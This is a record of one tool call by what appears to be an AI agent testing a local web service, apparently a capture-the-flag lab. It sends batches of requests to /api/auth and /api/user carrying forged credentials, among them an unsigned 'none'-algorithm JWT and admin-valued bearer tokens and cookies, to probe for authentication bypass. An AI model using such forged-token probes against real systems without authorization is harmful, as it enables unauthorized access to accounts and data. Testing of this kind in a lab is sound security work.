# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~5s, 逐个发送合法JSON body测试认证端点字段差异","directly_call_identifier":"probe_auth_single_json_fuzz","directly_call_tool_name":"batch_do_http_request","directly_call_tool_params":{"base-url":"http://127.0.0.1:32847","concurrent":5,"content-type":"application/json","headers":"Authorization: Bearer eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJzdWIiOiIxMjM0NTY3ODkwIiwibmFtZSI6IkpvaG4gRG9lIiwiaWF0IjoxNTE2MjM5MDIyfQ.\nAuthorization: Bearer admin\nAuthorization: Bearer token\nAuthorization: \nX-Token: admin\nCookie: session=admin\nCookie: token=admin","keyword":"flag,gold,bucket,token,secret,key,admin,user,error,valid,success,missing","max-body-size":4096,"method":"POST","paths":"/api/auth\n/api/auth\n/api/auth\n/api/auth\n/api/auth\n/api/auth\n/api/auth\n/api/auth\n/api/user\n/api/user\n/api/user\n/api/user","timeout":10},"next_movements":[{"id":"probe_auth_endpoint","op":"doing"},{"id":"probe_user_token_bypass","op":"doing"}]}
```

